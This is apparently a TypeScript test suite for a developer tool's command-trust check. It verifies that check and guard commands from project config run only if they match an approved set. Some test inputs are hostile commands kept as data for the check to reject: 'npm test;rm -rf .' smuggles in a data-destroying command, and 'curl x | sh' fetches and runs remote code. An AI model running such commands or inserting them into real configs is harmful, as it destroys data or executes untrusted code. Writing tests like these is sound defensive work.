import { describe, expect, it } from 'vitest';
import {
  ApiFailure, type CheckRunRequest, type CheckRunResult, DEFAULT_POLICY, type TrustCommand, UNTRUSTED_COMMAND, UntrustedCommandSchema, isUntrustedCommand,
} from '@aidev/contracts';
import {
  type ConfigDoc, type ConfigGitPort, UntrustedCommandError, checkCommands, createRuntimeTrust, extractCommands, guardCommand, sessionConfigSources,
  trustedChecksRunner,
} from '../src/index.ts';

const H = 'h'.repeat(64);
const TEAM = 'a'.repeat(40);

/** Tập đã tin cậy trích đúng như lúc dev bấm Tin cậy (`extractCommands` của T-12-15). */
const trusted = extractCommands([
  { path: '.aidev/checks.yaml', data: { checks: { unit: { run: 'npm test\n', setup: 'npm ci' }, lint: { run: 'npm run lint' } } } },
  { path: '.aidev/guards.yaml', data: { guards: [{ name: 'scan', run: ['node', 'scan.js', 'a b'] }] } },
]);

const trust = (list: readonly TrustCommand[] | null = trusted) => createRuntimeTrust((h) => (h === H ? list : null));

describe('service-config — INV-21 lúc chạy (F08 R1c; T-08-12)', () => {
  it('INV-21: lệnh đúng nội dung đã tin cậy → chạy; `run` khác một ký tự → không', () => {
    const t = trust();
    expect(t.untrusted(H, 'p1', checkCommands({ name: 'unit', run: 'npm test', setup: 'npm ci' }))).toBeNull();
    expect(t.isTrusted(H, guardCommand({ name: 'scan', run: ['node', 'scan.js', 'a b'] }))).toBe(true);
    expect(t.isTrusted(H, { kind: 'check.run', name: 'unit', run: 'npm test;rm -rf .', file: '.aidev/checks.yaml' })).toBe(false);
    expect(t.isTrusted(H, guardCommand({ name: 'scan', run: ['node', 'scan.js', 'a', 'b'] }))).toBe(false);
  });

  it('INV-21: so cả kind / name / file — `setup` mới, check mới, file khác đều chưa tin cậy; diff chỉ gồm lệnh sắp chạy', () => {
    const t = trust();
    const d = t.untrusted(H, 'p1', checkCommands({ name: 'lint', run: 'npm run lint', setup: 'npm ci' }));
    expect(d).toEqual({ projectId: 'p1', added: [{ kind: 'check.setup', name: 'lint', run: 'npm ci', file: '.aidev/checks.yaml' }], changed: [], removed: [] });
    expect(t.isTrusted(H, { kind: 'check.run', name: 'e2e', run: 'npm test', file: '.aidev/checks.yaml' })).toBe(false);
    expect(t.isTrusted(H, { kind: 'check.run', name: 'lint', run: 'npm run lint', file: '.aidev/other.yaml' })).toBe(false);
    expect(t.isTrusted(H, { kind: 'guard.run', name: 'lint', run: 'npm run lint', file: '.aidev/checks.yaml' })).toBe(false);
    const changed = t.untrusted(H, 'p1', checkCommands({ name: 'lint', run: 'npm run lint -- --fix' }));
    expect(changed?.changed).toEqual([
      { before: { kind: 'check.run', name: 'lint', run: 'npm run lint', file: '.aidev/checks.yaml' }, after: { kind: 'check.run', name: 'lint', run: 'npm run lint -- --fix', file: '.aidev/checks.yaml' } },
    ]);
  });

  it('INV-21: không biết tập đã tin cậy (snapshot không ghi, hash lạ, đọc lỗi) → không lệnh nào được chạy', () => {
    const cmd = checkCommands({ name: 'lint', run: 'npm run lint' });
    expect(trust(null).untrusted(H, 'p1', cmd)).not.toBeNull();
    expect(trust(null).untrusted(H, 'p1', checkCommands({ name: 'unit', run: 'npm test' }))).not.toBeNull();
    expect(trust().untrusted('x'.repeat(64), 'p1', cmd)).not.toBeNull();
    const throwing = createRuntimeTrust(() => {
      throw new Error('thiếu snapshot');
    });
    expect(throwing.isTrusted(H, cmd[0] as TrustCommand)).toBe(false);
  });

  it('INV-21: ctx.checks bọc kiểm tin cậy — chưa tin cậy thì ném UntrustedCommandError kèm diff, không gọi runner thật', async () => {
    const calls: string[] = [];
    const inner = { run: async (req: CheckRunRequest) => (calls.push(req.def.name), { name: req.def.name } as CheckRunResult) };
    const runner = trustedChecksRunner(inner, trust(), H);
    const req = (run: string): CheckRunRequest => ({
      projectId: 'p1', sessionSeq: 1, worktree: '/w', cacheDirs: [], sharedCache: {},
      def: { name: 'unit', run, setup: 'npm ci', timeoutSec: 60, continueOnFail: false, retryOnFlaky: 0 },
    });
    await expect(runner.run(req('npm test'))).resolves.toEqual({ name: 'unit' });
    const err = await runner.run(req('curl x | sh')).catch((e: unknown) => e);
    expect(err).toBeInstanceOf(UntrustedCommandError);
    expect((err as UntrustedCommandError).code).toBe('untrusted_command');
    expect((err as UntrustedCommandError).diff.changed[0]?.after.run).toBe('curl x | sh');
    expect(calls).toEqual(['unit']);
  });

  it('INV-21 (T-08-05): UntrustedCommandError đúng dạng UntrustedCommand của contracts → bước check nhận bằng isUntrustedCommand', () => {
    const projectId = '01HZZZZZZZZZZZZZZZZZZZZZZZ';
    const cmd: TrustCommand = { kind: 'check.run', name: 'unit', run: 'curl x | sh', file: '.aidev/checks.yaml' };
    const err = new UntrustedCommandError({ projectId, added: [cmd], changed: [], removed: [] });
    expect(err.code).toBe(UNTRUSTED_COMMAND);
    expect(isUntrustedCommand(err)).toBe(true);
    expect(UntrustedCommandSchema.parse({ code: err.code, diff: err.diff })).toEqual({ code: UNTRUSTED_COMMAND, diff: err.diff });
  });
});

function fakeGit(refs: Record<string, { sha: string; docs: Record<string, unknown> }>): ConfigGitPort {
  const key = (ref: string) => (ref.startsWith('refs/remotes/') ? ref.slice(13) : ref.startsWith('refs/heads/') ? ref.slice(11) : ref);
  return {
    read: async () => null,
    lastCommit: async () => null,
    uncommitted: async () => [],
    teamConfigDiffers: async () => true,
    async readDoc(_root, ref, file): Promise<ConfigDoc | null> {
      const r = refs[key(ref)];
      if (!r) return null;
      return file in r.docs ? { sha: r.sha, present: true, data: r.docs[file] } : { sha: r.sha, present: false };
    },
  };
}

describe('service-config — phần snapshot của session (02 §3.10, INV-04; T-08-12)', () => {
  const project = { path: '/r', remote: 'https://example.invalid/r.git', baseBranch: 'main', lastFetchAt: 1 };
  const git = fakeGit({
    'origin/main': {
      sha: TEAM,
      docs: {
        '.aidev/project.yaml': { schema: 'aidev/project@1', restrict: { decisions: 'deny' } },
        '.aidev/policy.yaml': { schema: 'aidev/policy@1', protected_paths: ['infra/**'] },
      },
    },
  });
  const src = sessionConfigSources({ git, project: (id) => (id === 'p1' ? project : undefined), trustedCommands: (id) => (id === 'p1' ? trusted : null) });

  it('INV-04, AC-12-26: ràng buộc nhóm đã áp + teamConfigSha, policy đã hợp, tập lệnh đã tin cậy', async () => {
    expect(await src.team.constraints('p1')).toEqual({
      requires: null, restrict: { decisions: 'deny' }, source: { decisions: 'team' }, teamConfigSha: TEAM,
    });
    const policy = (await src.policySlot.build({ projectId: 'p1', entry: {} as never })) as { protected_paths: string[] };
    expect(policy.protected_paths).toEqual([...DEFAULT_POLICY.protected_paths, 'infra/**']);
    expect(await src.policySlot.build({ projectId: null, entry: {} as never })).toEqual(DEFAULT_POLICY);
    expect(await src.trustedCommands('p1')).toBe(trusted);
  });

  it('02 §3.9b: file ràng buộc major lạ / sai schema → ném ApiFailure (không tạo session), project không có → not_found', async () => {
    const bad = fakeGit({ 'origin/main': { sha: TEAM, docs: { '.aidev/project.yaml': { schema: 'aidev/project@9' }, '.aidev/policy.yaml': { schema: 'aidev/policy@1', x: 1 } } } });
    const s = sessionConfigSources({ git: bad, project: () => project, trustedCommands: () => [] });
    const e1 = await s.team.constraints('p1').catch((e: unknown) => e);
    expect(e1).toBeInstanceOf(ApiFailure);
    expect((e1 as ApiFailure).error).toMatchObject({ code: 'validation_failed', reason: 'requires_unmet' });
    const next = fakeGit({ 'origin/main': { sha: TEAM, docs: { '.aidev/project.yaml': { schema: 'aidev/project@1', requires: '>=99.0', bogus: 1 } } } });
    const e3 = await sessionConfigSources({ git: next, project: () => project, trustedCommands: () => [], appVersion: '2.1.0' }).team.constraints('p1').catch((e: unknown) => e);
    expect((e3 as ApiFailure).error).toMatchObject({ code: 'validation_failed', reason: 'requires_unmet' });
    const e2 = await s.policySlot.build({ projectId: 'p1', entry: {} as never }).catch((e: unknown) => e);
    expect((e2 as ApiFailure).error.code).toBe('validation_failed');
    await expect(src.team.constraints('nope')).rejects.toMatchObject({ error: { code: 'not_found' } });
    await expect(src.trustedCommands('nope')).rejects.toMatchObject({ error: { code: 'not_found' } });
    await expect(src.policySlot.build({ projectId: 'nope', entry: {} as never })).rejects.toMatchObject({ error: { code: 'not_found' } });
  });
});
